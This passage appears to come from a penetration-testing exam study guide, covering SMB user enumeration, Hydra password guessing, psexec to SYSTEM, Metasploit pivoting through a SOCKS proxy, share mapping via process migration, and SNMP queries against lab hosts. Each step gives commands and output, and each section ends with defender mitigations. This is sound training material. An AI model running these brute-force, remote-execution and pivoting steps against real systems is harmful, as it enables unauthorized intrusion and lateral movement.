- `Documents`, `Downloads`, and `Public` are custom shares. Those are the
  ones with data.
- The SMB1 reconnect error is normal on a modern host. The share list
  above it is still valid.

**Useful variations:**

- All SMB scripts: `nmap -p445 --script "smb-*" 10.4.30.139`
- Share enumeration: `nmap -p445 --script smb-enum-shares 10.4.30.139`
- Null session check: `smbclient -L //10.4.30.139 -N`
- Connect to one share: `smbclient //10.4.30.139/Public -N`

**Common mistakes and fixes:**

- Treating `open|filtered` as open. Fix: it is unknown. Try a TCP check or
  a different probe.
- Reading the SMB1 reconnect error as a failure. Fix: the share list above
  it is the result. The error is about the workgroup browser, not SMB.
- Forgetting the `--script` name. Fix: `nmap -p445 --script smb-protocols`
  is one script. `--script "smb-*"` is all of them.
- Running `nbtscan` on a routed subnet. Fix: NetBIOS name queries are
  broadcast and do not cross routers. Scan the local subnet only.

**Worked example.** You scan 10.4.30.139. `smb-protocols` shows SMB1 and
`smb-security-mode` shows guest access with signing disabled. You write
down three findings: SMB1 enabled, null session allowed, signing off. Any
one of them is a reportable weakness. Together they set up the relay in
3.15.

**Lab question angle:** "Is SMB signing enabled on the target?" Answer:
read `message_signing` from `smb-security-mode`. "Which SMB dialects does
the host support?" Answer: list every line under `dialects`.

**Why it works and how defenders stop it:** SMB answers configuration
questions before authentication, by design, so clients can negotiate.
Defenders disable SMB1, require signing, disable guest access, and restrict
445 to file servers.

**Memory aid:** Protocols, security, users, shares. Four scripts, four
questions.

### 3.7 SMB User Enumeration and Password Attacks

**In one line:** `smb-enum-users` gives you the account list, Hydra guesses
the passwords, and psexec turns a working admin login into SYSTEM.

**Theory in simple words.** SMB user enumeration asks the server for its
account list through the SAMR or LSA RPC interface. Each account has a
relative identifier, or RID. RIDs are assigned in order. 500 is the
built-in Administrator, 501 is Guest, and the first normal account is
usually 1000 or 1001. A RID far above 1000 is a real user.

Once you have usernames, SMB becomes a password guessing target. SMB has
no lockout by default on a standalone server, and a local admin account
can log in over the network. Hydra speaks the SMB protocol and reports
each working pair.

A working local admin credential is not just file access. PsExec uses it
to run a command as SYSTEM. It uploads a small service binary to
`ADMIN$`, registers it as a Windows service, starts it, and the service
runs your command as the highest local account.

Analogy: user enumeration is reading the staff list on the wall. Hydra is
trying every key on the keyring. PsExec is using the master key to walk
into the server room and switch on a machine of your own.

**How it works:**

1. Nmap asks the server for its user list over RPC.
2. The server returns names, RIDs, and flags.
3. You save the names to a file.
4. Hydra pairs each name with each password and attempts a login.
5. Each success prints host, login, and password.
6. PsExec authenticates with a working admin pair and creates a service.

**Hands-on: enumerate, guess, connect.**

Command 1, users:

```bash
nmap -p445 --script smb-enum-users.nse 10.4.30.139
```

Output (two long lines are wrapped here for width):

```text
| smb-enum-users:
|   ATTACKDEFENSE\admin (RID: 1009)
|     Flags: Normal user account, Password does not expire
|   ATTACKDEFENSE\Administrator (RID: 500)
|     Description: Built-in account for administering the
|     computer/domain
|     Flags: Normal user account, Password does not expire
|   ATTACKDEFENSE\Guest (RID: 501)
|     Description: Built-in account for guest access to the
|     computer/domain
|     Flags: Password not required, Normal user account,
|     Account disabled, Password does not expire
|_  ATTACKDEFENSE\root (RID: 1010)
|     Flags: Normal user account, Password does not expire
```

How to read it:

- `ATTACKDEFENSE` is the workgroup or domain name. The account is
  `ATTACKDEFENSE\admin`.
- RID 500 is Administrator, RID 501 is Guest. Both are built in.
- RID 1009 `admin` and RID 1010 `root` are custom accounts. Someone added
  them, and custom accounts often have weak passwords.
- Guest is disabled, so a guest login will fail even though the share list
  worked. Guest listing and guest login are different permissions.

Command 2, Hydra:

```bash
hydra -L users.txt \
  -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
  demo.ine.local smb
```

Part by part:

- `-L users.txt` is a file with one username per line. Create it from the
  enumeration output.
- `-P` is the password list. The Metasploit `unix_passwords.txt` has 1009
  entries.
- `demo.ine.local` is the target. Hydra resolves it to 10.4.30.139.
- `smb` is the protocol module.

Output (three long lines are wrapped here for width):

```text
Hydra v9.2 (c) 2021 by van Hauser/THC & David Maciejak
[INFO] Reduced number of tasks to 1 (smb does not like parallel
connections)
[DATA] max 1 task per 1 server, overall 1 task, 3027 login tries
(1:3/p:1009), ~3027 tries per task
[DATA] attacking smb://demo.ine.local:445/
[445][smb] host: demo.ine.local login: admin password: tinkerbell
[445][smb] host: demo.ine.local login: administrator
password: password1
[445][smb] host: demo.ine.local login: root password: elizabeth
1 of 1 target successfully completed, 3 valid passwords found
```

How to read it:

- `Reduced number of tasks to 1` is Hydra protecting you. SMB sessions do
  not tolerate parallel logins, so it serialises them.
- `3027 login tries (1:3/p:1009)` means 3 usernames times 1009 passwords.
- `[445][smb]` is port and protocol.
- Three hits: `admin:tinkerbell`, `administrator:password1`,
  `root:elizabeth`.
- `3 valid passwords found` is the summary.

Command 3, psexec:

```bash
psexec.py administrator@demo.ine.local
```

Output (the version line is wrapped here for width):

```text
Impacket v0.9.25.dev1+20220131.200424.badf09d
Copyright 2021 SecureAuth Corporation
Password:
[*] Requesting shares on demo.ine.local.....
[*] Found writable share ADMIN$
[*] Uploading file tMGnDgwX.exe
[*] Opening SVCManager on demo.ine.local.....
[*] Creating service pCJa on demo.ine.local.....
[*] Starting service pCJa.....
[!] Press help for extra shell commands
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.
```

How to read it:

- `Password:` is the prompt. You type `password1` and press Enter.
- `Found writable share ADMIN$` confirms the account is a local admin.
- `Uploading file` is the service binary. The random name changes each
  run.
- `Creating service` and `Starting service` are the two steps that turn
  the binary into SYSTEM.
- The `Microsoft Windows [Version 6.3.9600]` banner is Windows 8.1 or
  Server 2012 R2. You now have a shell.

**Useful variations:**

- One user, many passwords:
  `hydra -l administrator -P pass.txt 10.4.30.139 smb`
- Check a single pair: `hydra -l admin -p tinkerbell 10.4.30.139 smb`
- Impacket alternatives: `smbexec.py`, `wmiexec.py`, `atexec.py`. Each
  uses a different remote execution method.
- Metasploit: `use exploit/windows/smb/psexec`, then set `SMBUser`,
  `SMBPass`, and `RHOSTS`.

**Common mistakes and fixes:**

- Running Hydra with the default task count. Fix: Hydra reduces it
  automatically for SMB, but you can set `-t 1` yourself.
- Using the workgroup name in the username. Fix: pass `admin`, not
  `ATTACKDEFENSE\admin`, unless the tool asks for a domain.
- Forgetting the password prompt in psexec. Fix: it waits for input. Type
  the password and press Enter.
- Expecting psexec to work with a normal user. Fix: it needs write access
  to `ADMIN$`, which means local admin.

**Worked example.** You enumerate four users, save the three enabled ones,
and run Hydra. You get `administrator:password1`. You run
`psexec.py administrator@demo.ine.local`, type the password, and land on
`C:\Windows\system32>`. `whoami` returns `nt authority\system`. That is
the highest privilege on the host and the starting point for the pivot in
3.8.

**Lab question angle:** "What is the RID of the built-in Administrator?"
Answer: 500. "Which account has a weak password?" Answer: the Hydra hit.
"Which tool gives a SYSTEM shell from an SMB credential?" Answer: psexec.

**Why it works and how defenders stop it:** people choose weak passwords
and reuse them, and local admin accounts can log in remotely by default.
Defenders enforce long passwords, disable local account remote logon,
enable SMB signing, and alert on service creation events (Windows event
7045).

**Memory aid:** Enumerate names, guess keys, psexec opens the service
door.

### 3.8 Pivoting with autoroute and a SOCKS Proxy

**In one line:** A route inside Metasploit lets its modules reach the
second subnet, and a SOCKS proxy lets every other tool do the same.

**Theory in simple words.** Pivoting is using one compromised host as a
stepping stone to reach a network you cannot route to directly. The exam
lab has a DMZ and hidden internal subnets, so pivoting decides most
results.

There are two halves:

- Inside Metasploit, `autoroute` adds a route to the second subnet through
  the session. Modules then send traffic through the session without any
  extra tool.
- Outside Metasploit, a SOCKS proxy listens on your machine and forwards
  each connection through the session. Tools that support SOCKS, or that
  can be wrapped by proxychains, then reach the second subnet.

The notes use `auxiliary/server/socks_proxy` with version 4a on port 9050,
because that is what the default proxychains config expects.

Analogy: autoroute is a company driver who knows the back roads and takes
your parcels. A SOCKS proxy is a post office box that forwards anything
you drop in it, whoever the sender is.

**How it works:**

1. You have a session on the first host.
2. `autoroute -s 10.4.26.0/20` adds a route through that session.
3. Metasploit modules now reach 10.4.26.0/20.
4. `socks_proxy` starts a local listener that forwards through the route.
5. proxychains intercepts a tool's connections and sends them to the
   listener.
6. The tool reaches the second host as if it were local.

**Hands-on: add the route and the proxy.**

Command 1, in the Meterpreter session:

```bash
run autoroute -s 10.4.26.0/20
```

Output:

```text
[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[*] Adding a route to 10.4.26.0/255.255.240.0...
[+] Added route to 10.4.26.0/255.255.240.0 via 10.4.30.139
Use the -p option to list all active routes
```

- `run autoroute` is the old script form. The warning tells you the modern
  module is `post/multi/manage/autoroute`. Both work.
- `-s` is the subnet to add.
- `via 10.4.30.139` confirms the route goes through the session host.

Command 2, find the proxy module:

```bash
search socks
```

Output:

```text
   0  auxiliary/server/socks_proxy   .  normal  No  SOCKS Proxy Server
   1  auxiliary/server/socks_unc     .  normal  No  SOCKS Proxy UNC
   2  auxiliary/scanner/http/sockso_traversal  ...  Directory Traversal
```

- `socks_proxy` is the one you want. `socks_unc` is a Windows UNC path
  trick, not a proxy. The third hit is unrelated.

Command 3, configure it:

```bash
use auxiliary/server/socks_proxy
set VERSION 4a
set SRVPORT 9050
exploit
```

Output:

```text
VERSION => 4a
SRVPORT => 9050
[*] Auxiliary module running as background job 0.
[*] Starting the SOCKS proxy server
```

- `VERSION 4a` matches the `socks4` line in proxychains.
- `SRVPORT 9050` matches the port in proxychains.
- `exploit` starts the listener as a background job.

Command 4, use it:

```bash
proxychains nmap demo1.ine.local -sT -Pn -sV -p 445
```

Part by part:

- `proxychains` wraps the command and redirects its TCP connections.
- `-sT` is a full connect scan. A SOCKS proxy can only carry a completed
  TCP connection, so a raw SYN scan cannot work through it.
- `-Pn` skips discovery, because ICMP does not travel through the proxy.
- `-p 445` keeps the scan to one port.

Output (two long lines are wrapped here for width):

```text
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.15
Starting Nmap 7.92 ( https://nmap.org ) at 2024-05-09 22:09 IST
[proxychains] Strict chain ... 127.0.0.1:9050 ... 10.4.26.4:445
... OK
Nmap scan report for demo1.ine.local (10.4.26.4)
Host is up (0.072s latency).
PORT    STATE SERVICE      VERSION
445/tcp open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012
microsoft-ds
Service Info: OS: Windows Server 2008 R2 - 2012
```

How to read it:

- `Strict chain` is the path: proxychains, then the SOCKS listener, then
  the target.
- `OK` means the proxy accepted the connection.
- The version string confirms a second Windows host on the internal
  subnet.

Command 5, use the session directly:

```bash
migrate -N explorer.exe
shell
net view 10.4.26.4
```

Output:

```text
[*] Migrating from 1892 to 2704...
[*] Migration completed successfully.
Process 1388 created.
Channel 1 created.
Shared resources at 10.4.26.4
Share name  Type  Used as  Comment
Documents   Disk
K           Disk
The command completed successfully.
```

- `migrate -N explorer.exe` moves the session into a normal user process.
  Section 3.12 explains why that matters.
- `net view` lists the shares on the second host.

**Useful variations:**

- Route a single host: `run autoroute -s 10.4.26.4/32`
- List routes: `run autoroute -p`
- Forward one port instead of a proxy:
  `portfwd add -l 445 -p 445 -r 10.4.26.4`
- Modern autoroute module: `use post/multi/manage/autoroute`, then
  `set SUBNET 10.4.26.0` and `run`.

**Common mistakes and fixes:**

- Using `-sS` through proxychains. Fix: use `-sT`. A half-open scan needs
  raw packets, and the proxy only forwards full connections.
- Starting the proxy on 1080 and leaving proxychains on 9050. Fix: make
  the two match. Check `/etc/proxychains4.conf`.
- Forgetting `-Pn`. Fix: proxychains cannot carry ICMP, so discovery
  fails and Nmap reports the host down.
- Adding a route for the wrong subnet. Fix: read the target IP from the
  first host's ARP cache or from `ipconfig`, then add that subnet.

**Worked example.** You have SYSTEM on 10.4.30.139. `ipconfig` shows a
second interface on 10.4.26.0/20. You add the route, start the proxy on
9050, and run proxychains nmap. Port 445 is open on 10.4.26.4. You then
map its shares with `net use` in 3.9.

**Lab question angle:** "Which Metasploit command adds a route through a
session?" Answer: `run autoroute -s <subnet>`. "Why must nmap use `-sT`
through proxychains?" Answer: a SOCKS proxy forwards full TCP connections,
not raw SYN packets.

**Why it works and how defenders stop it:** the first host is trusted
inside its own network, so its traffic is allowed. Defenders segment
networks, require host firewalls, and monitor for a single host opening
many internal connections.

**Memory aid:** autoroute for Metasploit, socks_proxy for everything else.

### 3.9 Mapping Shares Through the Pivot

**In one line:** `net use` attaches a remote share to a drive letter, and
`dir` reads it like a local folder.

**Theory in simple words.** Windows can map a shared folder to a drive
letter. After the mapping, the share behaves like a local disk: `dir`,
`copy`, and `type` all work. You do this from the compromised host because
that host can reach the internal server and you cannot.

The notes map two shares from 10.4.26.4: `Documents` to drive D and the
administrative share `K$` to drive K. Then `dir D:` shows two files,
`Confidential.txt` and `FLAG2.txt`.

Analogy: the share is a shelf in another building. `net use` gives you a
label for that shelf in your own office, so you can reach it without
walking over every time.

**How it works:**

1. The session runs a shell on the first host.
2. `net use` authenticates to the second host, using the current session
   token or a supplied credential.
3. Windows creates a drive letter that points at the share.
4. `dir` lists the share through the SMB connection.
5. The connection stays open until you delete it or log off.

**Hands-on: map and read.**

Command 1, map the shares:

```bash
net use D: \\10.4.26.4\Documents
net use K: \\10.4.26.4\K$
```

Output:

```text
The command completed successfully.
The command completed successfully.
```

- `net use` is the Windows command that connects to a share.
- `D:` is the local drive letter you choose. It must be free.
- `\\10.4.26.4\Documents` is the UNC path: two backslashes, host, share.
- `K$` is an administrative share. The `$` hides it from a normal browse
  list, but it is still reachable if you have admin rights.

Command 2, read the drive:

```bash
dir D:
```

Output:

```text
 Volume in drive D has no label.
 Volume Serial Number is 5CD6-020B

 Directory of D:\

01/04/2022  05:22 AM    <DIR>          .
01/04/2022  05:22 AM    <DIR>          ..
01/04/2022  05:07 AM             1,425 Confidential.txt
01/04/2022  05:22 AM                70 FLAG2.txt
               2 File(s)          1,495 bytes
               2 Dir(s)   6,604,689,408 bytes free
```

How to read it:

- `.` and `..` are the current and parent directory. Every Windows listing
  has them.
- `Confidential.txt` is 1,425 bytes. That is a document, not a flag.
- `FLAG2.txt` is 70 bytes. A small text file with a token inside is the
  flag pattern.
- `2 File(s) 1,495 bytes` is the total. 1,425 plus 70 is 1,495, so the
  listing is complete.

Command 3, read the file:

```bash
type D:\FLAG2.txt
```

- `type` prints a text file in a Windows shell.
- In a Meterpreter shell, `cat` also works because Meterpreter intercepts
  it. In a plain `cmd` shell, use `type`.

**Useful variations:**

- List without mapping: `dir \\10.4.26.4\Documents`
- Map with credentials: `net use D: \\10.4.26.4\Documents /user:admin
  password1`
- Remove a mapping: `net use D: /delete`
- List current mappings: `net use`

**Common mistakes and fixes:**

- Reusing a drive letter. Fix: pick a free one, or run `net use` to see
  what is taken.
- Forgetting the double backslash. Fix: a UNC path starts with `\\`.
- Mapping `C$` and expecting the whole disk. Fix: administrative shares
  give the root of that volume, but only to an admin. A normal user gets
  access denied.
- Reading the file in the wrong shell. Fix: `type` in `cmd`, `cat` in
  Meterpreter or Linux.

**Worked example.** You have SYSTEM on 10.4.30.139 and a route to
10.4.26.0/20. You map `Documents` to D and `K$` to K, run `dir D:`, and
find `FLAG2.txt`. You run `type D:\FLAG2.txt` and record the token. The
`Confidential.txt` file is the next read, because the name says it holds
data worth reporting.

**Lab question angle:** "How do you access a share from a compromised
Windows host?" Answer: `net use <drive>: \\<host>\<share>`, then `dir`.
"What does the `$` in `C$` mean?" Answer: it is an administrative share,
hidden from browse lists.

**Why it works and how defenders stop it:** the compromised host already
has a valid session and network access, so the second server trusts it.
Defenders remove local admin rights from service accounts, disable
administrative shares where possible, and segment servers from
workstations.

**Memory aid:** `net use` gives the shelf a name, `dir` reads it.

### 3.10 Null Sessions and Guest Access

**In one line:** A null session is an SMB connection with no username and
no password, and older servers still answer it.

**Theory in simple words.** A null session is an anonymous logon. The
client sends an empty username and an empty password, and the server
decides what an anonymous user may see. On old Windows versions this
leaked the user list, the share list, and the password policy. On modern
versions it is mostly limited to the share list, and often disabled.

The notes explain the guest account in the same breath. Guest is a real
account with a blank password by default, and it is disabled on modern
Windows. Guest listing and guest login are different: a server can let an
anonymous client list shares and still refuse a guest logon.

The notes also define smbclient: a client that talks to an SMB or CIFS
server with an FTP-like interface. You use it to list shares, download
files, upload files, and read directory information.

Analogy: a null session is walking into a lobby with no badge. Some
buildings let you read the directory on the wall. Very few let you into
the offices.

**How it works:**

1. The client sends an SMB session setup with an empty username.
2. The server maps it to the anonymous or guest token.
3. The client asks for the share list over the `IPC$` pipe.
4. The server returns the shares the anonymous token may see.
5. Any further access depends on the share permissions.

**Hands-on: test for a null session.**

Command 1, security mode on the second lab host:

```bash
nmap -p445 --script smb-security-mode demo.ine.local
```

Output:

```text
Nmap scan report for demo.ine.local (10.0.19.243)
PORT    STATE SERVICE
445/tcp open  microsoft-ds
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
```

How to read it:

- `account_used: guest` is the script telling you it got in as guest. The
  notes make this explicit: the Nmap SMB scripts use the guest user by
  default.
- You can give the script another user, but then you need valid
  credentials. That is the trade: anonymous access or a real account.
- `message_signing: disabled` again means a relay would be accepted.

Command 2, list shares with no credentials:

```bash
smbclient -L //10.0.19.243 -N
```

- `-N` means no password. It sends an empty password with the current
  user, which is the null session attempt.
- The notes describe this as the next step and the capture ends there. Run
  it and read the share list. If it prints shares, the null session works.

Command 3, connect to one share:

```bash
smbclient //10.0.19.243/Public -N
```

- The first argument is the UNC path in smbclient form: `//host/share`.
- `-N` again means no password.
- At the `smb: \>` prompt, `ls` lists, `get file` downloads, `put file`
  uploads, and `exit` leaves.

**Useful variations:**

- With a user: `smbclient //10.0.19.243/Public -U admin`
- With a domain: `smbclient //10.0.19.243/Public -U DOMAIN/admin`
- One command, no prompt: `smbclient //host/share -N -c "ls; get file"`
- Check the guest account: `nmap -p445 --script smb-enum-users` and look
  for `Guest` and its flags.

**Common mistakes and fixes:**

- Confusing a null session with guest login. Fix: null is no username,
  guest is the Guest account. A server can allow one and block the other.
- Assuming `-N` always works. Fix: modern Windows disables anonymous
  access by default. A failure is a finding too: it tells you the host is
  hardened.
- Forgetting the `//` prefix. Fix: smbclient uses `//host/share`, not
  `\\host\share`. The backslash form is for Windows commands.

**Worked example.** `smb-security-mode` reports `account_used: guest` on
10.0.19.243. You run `smbclient -L //10.0.19.243 -N` and get a share list
with no password. You record "anonymous SMB listing enabled". That is a
low-severity finding on its own, and a way in when a share holds data.

**Lab question angle:** "What is a null session?" Answer: an SMB
connection with an empty username and password. "Which command tests for
one?" Answer: `smbclient -L //host -N`.

**Why it works and how defenders stop it:** anonymous access exists for
legacy compatibility. Defenders set
`RestrictAnonymous=1`, disable the Guest account, and require signing.

**Memory aid:** Null is no name. Guest is a name with no password.

### 3.11 The Pivot Lab, Step by Step

**In one line:** The same pivot as 3.8, run against a second lab network,
with the config file and module options shown in full.

**Theory in simple words.** This block is the course's own walkthrough of
pivoting, from a session on 10.0.19.243 to a scan of 10.0.28.125. The
tools were introduced in 3.8. What is new here is the order of the steps
and the two configuration details that break a pivot when they are wrong:
the proxychains proxy line and the SOCKS module version.

The notes state the problem plainly: you can reach demo1.ine.local
(10.0.28.125) from the compromised host, but not from Kali. So you add a
route through the session, then a proxy, then run the tool through the
proxy.

Analogy: you cannot drive to the warehouse, but your delivery driver can.
You give the driver the address (route) and a radio (proxy) so you can
keep sending instructions.

**How it works:**

1. Background the Meterpreter session.
2. Add the route with `autoroute`.
3. Read `/etc/proxychains4.conf` and note the proxy line.
4. Start `socks_proxy` on the same port and version.
5. Run the tool through proxychains.
6. Confirm the result and keep the session for the next step.

**Hands-on: the walkthrough.**

Step 1, add the route. The notes first press Ctrl+C to leave the shell,
answer `y` to terminate the channel, then run:

```bash
run autoroute -s 10.0.28.125/20
```

Output:

```text
[!] Meterpreter scripts are deprecated. Try post/multi/manage/autoroute.
[*] Adding a route to 10.0.28.125/255.255.240.0...
[+] Added route to 10.0.28.125/255.255.240.0 via 10.0.19.243
```

- `10.0.28.125/20` is the target address written with a prefix length. The
  route covers 10.0.28.0 to 10.0.28.255 and the neighbouring ranges in
  that /20.
- `via 10.0.19.243` is the session host.

Step 2, read the proxy config:

```bash
cat /etc/proxychains4.conf
```

Output (the end of the file):

```text
# (auth types supported: "basic"-http  "user/pass"-socks)
#
[ProxyList]
# add proxy here ...
# meanwile
# defaults set to "tor"
socks4  127.0.0.1 9050
```

How to read it:

- `[ProxyList]` is the section proxychains reads.
- `socks4 127.0.0.1 9050` is the only active line. It says: send traffic
  to a SOCKS4 proxy on localhost port 9050.
- The `#` lines are comments. `meanwile` is a typo in the shipped file,
  not your problem.

Step 3, start the proxy. The notes background the session first, then:

```bash
use auxiliary/server/socks_proxy
show options
```

Output (the long description is wrapped here for width):

```text
Module options (auxiliary/server/socks_proxy):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   SRVHOST   0.0.0.0          yes       The local host or network
                                       interface to listen on.
   SRVPORT   1080             yes       The port to listen on
   VERSION   5                yes       The SOCKS version to use
                                       (Accepted: 4a, 5)

When VERSION is 5:

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   PASSWORD                   no        Proxy password for SOCKS5
   USERNAME                   no        Proxy username for SOCKS5
```

How to read it:

- `SRVPORT 1080` and `VERSION 5` are the defaults. Both are wrong for the
  shipped proxychains config.
- `SRVHOST 0.0.0.0` listens on every interface. That is fine in a lab.
- `PASSWORD` and `USERNAME` only appear when the version is 5. With 4a
  there is no authentication.

Step 4, change both values and run:

```bash
set SRVPORT 9050
set VERSION 4a
exploit
jobs
```

Output:

```text
SRVPORT => 9050
VERSION => 4a
[*] Auxiliary module running as background job 0.
[*] Starting the SOCKS proxy server

Jobs
====

  Id  Name
  --  ----
  0   Auxiliary: server/socks_proxy
```

- `jobs` lists background modules. Job 0 is the proxy.
- If the job is missing, the module failed to start. Read the line above
  it.

Step 5, scan through the proxy:

```bash
proxychains nmap demo1.ine.local -sT -Pn -sV -p 445
```

Output:

```text
[proxychains] Strict chain ... 127.0.0.1:9050 ... 10.0.28.125:445
... OK
PORT    STATE SERVICE      VERSION
445/tcp open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012
```

The notes then say: port 445 is open, so continue to the share step in
3.12.

**Useful variations:**

- Check the route table: `run autoroute -p`
- Use the modern module:
  `use post/multi/manage/autoroute`, `set SUBNET 10.0.28.0`, `run`
- Change the proxychains file instead of the module: edit the last line to
  `socks5 127.0.0.1 1080` and leave the module on its defaults.
- Test the proxy alone: `proxychains curl -s http://10.0.28.125/`

**Common mistakes and fixes:**

- Starting the proxy on 1080 and leaving proxychains on 9050. Fix: change
  one to match the other. The notes change the module, not the file.
- Using version 5 with a `socks4` line. Fix: set `VERSION 4a`, or change
  the file to `socks5`.
- Forgetting to background the session. Fix: you cannot run msfconsole
  commands from inside a Meterpreter prompt. Type `background` first.
- Leaving the old shell channel open. Fix: press Ctrl+C and answer `y`, as
  the notes do, before running the next command.

**Worked example.** You have a session on 10.0.19.243. You add the route
for 10.0.28.125/20, start the proxy on 9050 with version 4a, and run
proxychains nmap. Port 445 answers. You now know the second host is a
Windows file server and the pivot works.

**Lab question angle:** "Which file does proxychains read?" Answer:
`/etc/proxychains4.conf`. "Which two module options must match it?"
Answer: `SRVPORT` and `VERSION`.

**Why it works and how defenders stop it:** the route and the proxy both
ride the existing session, so no new inbound connection is needed.
Defenders watch for a single host making many internal connections, and
they segment the internal network so one foothold cannot reach everything.

**Memory aid:** Route, read the config, match the port, run the tool.

### 3.12 Reading the Pivot Shares

**In one line:** A SYSTEM shell is denied on `net view`, and migrating to
`explorer.exe` fixes it because the session then carries the logged-on
user's network identity.

**Theory in simple words.** This is the most useful lesson in the module
and the easiest to misread. The notes run `net view 10.0.28.125` from a
SYSTEM shell and get `System error 5 has occurred. Access is denied.`
Nothing is broken. SYSTEM is the local machine account, and on the network
it authenticates as the computer account, which has no rights on the
remote share.

The fix is `migrate -N explorer.exe`. Migration moves the Meterpreter
payload into another process. `explorer.exe` runs as the user who logged
on interactively, so the session inherits that user's token. The same
`net view` then succeeds and lists two shares.

Analogy: SYSTEM is the building's maintenance key. It opens every door
inside, but the neighbouring building does not recognise it. The user's
badge is accepted next door.

**How it works:**

1. The session starts as SYSTEM, from the psexec service.
2. `net view` uses the session's network token, which is the machine
   account.
3. The remote server refuses the machine account.
4. `migrate -N explorer.exe` injects into a process owned by the logged-on
   user.
5. The session now uses that user's token for network access.
6. `net view` succeeds and lists the shares.

**Hands-on: the failure and the fix.**

Command 1, the failure:

```bash
sessions -i 1
shell
net view 10.0.28.125
```

Output:

```text
[*] Starting interaction with 1...
Process 1272 created.
Channel 7 created.
Microsoft Windows [Version 6.3.9600]
System error 5 has occurred.

Access is denied.
```

- `sessions -i 1` re-enters session 1.
- `shell` opens a `cmd` channel.
- `System error 5` is Windows error 5, access denied. It is a permission
  error, not a network error.

Command 2, the fix:

```bash
migrate -N explorer.exe
shell
net view 10.0.28.125
```

Output:

```text
[*] Migrating from 888 to 2764...
[*] Migration completed successfully.
Process 2260 created.
Channel 1 created.
Shared resources at 10.0.28.125

Share name  Type  Used as  Comment
Documents   Disk
K           Disk
The command completed successfully.
```

- `-N` takes a process name, not a PID. Meterpreter finds the first
  matching process.
- `Migrating from 888 to 2764` is the old PID and the new PID.
- The share list now appears. `Documents` and `K` are the two shares.

Command 3, map and read:

```bash
net use D: \\10.0.28.125\Documents
net use K: \\10.0.28.125\K$
dir D:
```

Output:

```text
The command completed successfully.
The command completed successfully.
 Volume in drive D has no label.
 Volume Serial Number is 5CD6-020B

 Directory of D:\

01/04/2022  05:22 AM    <DIR>          .
01/04/2022  05:22 AM    <DIR>          ..
01/04/2022  05:07 AM             1,425 Confidential.txt
01/04/2022  05:22 AM                70 FLAG2.txt
               2 File(s)          1,495 bytes
               2 Dir(s)   6,608,797,696 bytes free
```

- The two commands and the listing were introduced in 3.9. The only
  difference here is the target IP, 10.0.28.125 instead of 10.4.26.4.
- The file sizes and names are identical because this is the same lab
  image on a different network.

**Useful variations:**

- List processes before migrating: `ps | grep explorer`
- Migrate by PID: `migrate 2764`
- Check the token: `getuid` before and after the migration
- Use the user's credentials directly:
  `net use D: \\10.0.28.125\Documents /user:ATTACKDEFENSE\admin
  password1`

**Common mistakes and fixes:**

- Treating `Access is denied` as a dead end. Fix: migrate to a user
  process and retry.
- Migrating to `lsass.exe` or a SYSTEM process. Fix: that keeps the
  machine token. Use `explorer.exe`.
- Migrating and losing the session. Fix: pick a stable process. A service
  that restarts can kill the payload.
- Forgetting that `net view` needs the Computer Browser service on old
  networks. Fix: if `net view` fails for both tokens, use `net use`
  directly with the share name.

**Worked example.** You get SYSTEM on 10.0.19.243, add the route, and try
`net view 10.0.28.125`. Access denied. You migrate to `explorer.exe`,
retry, and see `Documents` and `K`. You map both and read `FLAG2.txt`.
The lesson goes in your notes: SYSTEM is local, the user token is network.

**Lab question angle:** "Why does `net view` fail as SYSTEM?" Answer: the
machine account has no rights on the remote share. "How do you fix it?"
Answer: migrate to a process owned by the logged-on user, such as
`explorer.exe`.

**Why it works and how defenders stop it:** process migration is a normal
Meterpreter feature and leaves few traces. Defenders restrict local admin
rights, enable Credential Guard, and alert on process injection.

**Memory aid:** SYSTEM owns the box, the user owns the network.

### 3.13 SNMP

**In one line:** SNMP is the UDP protocol that lets a management station
read and set values on network devices, and its only password is a
community string.

**Theory in simple words.** SNMP stands for Simple Network Management
Protocol. It is an application layer protocol that usually runs over UDP.
It has three parts:

- The manager: the system that asks the questions. That is you, with
  snmpwalk.
- The agent: the software on the device that answers.
- The MIB: the Management Information Base, a tree of every value the
  device exposes. Each value has an object identifier, or OID, which is a
  dotted number such as `.1.3.6.1.2.1.1.1`.

There are three versions:

- SNMPv1: the original. Authentication is a community string, which is a
  plain text password.
- SNMPv2c: adds bulk transfers. Still uses a community string.
- SNMPv3: adds encryption, message integrity, and user-based
  authentication.

Ports: 161 UDP for queries, 162 UDP for traps. A trap is an unsolicited
alert the agent sends to the manager.

Analogy: SNMP is a building manager with a clipboard. You show a password
(the community string) and ask about the heating, the doors, and who works
there. The MIB is the clipboard's index.

**How it works:**

1. The manager sends a GET request to UDP 161 with a community string.
2. The agent checks the string.
3. If it matches, the agent returns the value for that OID.
4. A GETNEXT walks the tree one OID at a time. snmpwalk automates this.
5. A GETBULK does the same in larger chunks on v2c and v3.
6. A trap goes the other way, from agent to manager on UDP 162.

**Hands-on: read one value.**

> **ADDED CONTEXT:** the notes show the theory and the enumeration output.
> This single query shows the request and the reply in the smallest form.

```bash
snmpget -v1 -c public 10.4.25.28 .1.3.6.1.2.1.1.1.0
```

Part by part:

- `snmpget` asks for one OID.
- `-v1` selects SNMP version 1.
- `-c public` is the community string.
- `10.4.25.28` is the agent.
- `.1.3.6.1.2.1.1.1.0` is the system description OID. The trailing `.0`
  selects the single instance.

Output:

```text
SNMPv2-MIB::sysDescr.0 = STRING: Hardware: Intel64 Family 6 Model 79
    Software: Windows Version 6.3 (Build 17763 Multiprocessor Free)
```

How to read it:

- `SNMPv2-MIB::sysDescr.0` is the name of the OID.
- `STRING:` is the type.
- The value tells you the hardware and the Windows build. That is free
  reconnaissance.

**Useful variations:**

- Walk the whole tree: `snmpwalk -v1 -c public 10.4.25.28`
- Walk one branch: `snmpwalk -v1 -c public 10.4.25.28 .1.3.6.1.2.1.1`
- Try v2c: `snmpwalk -v2c -c public 10.4.25.28`
- Set a value (write access): `snmpset -v1 -c private 10.4.25.28 <OID> s
  "value"`

**Common mistakes and fixes:**

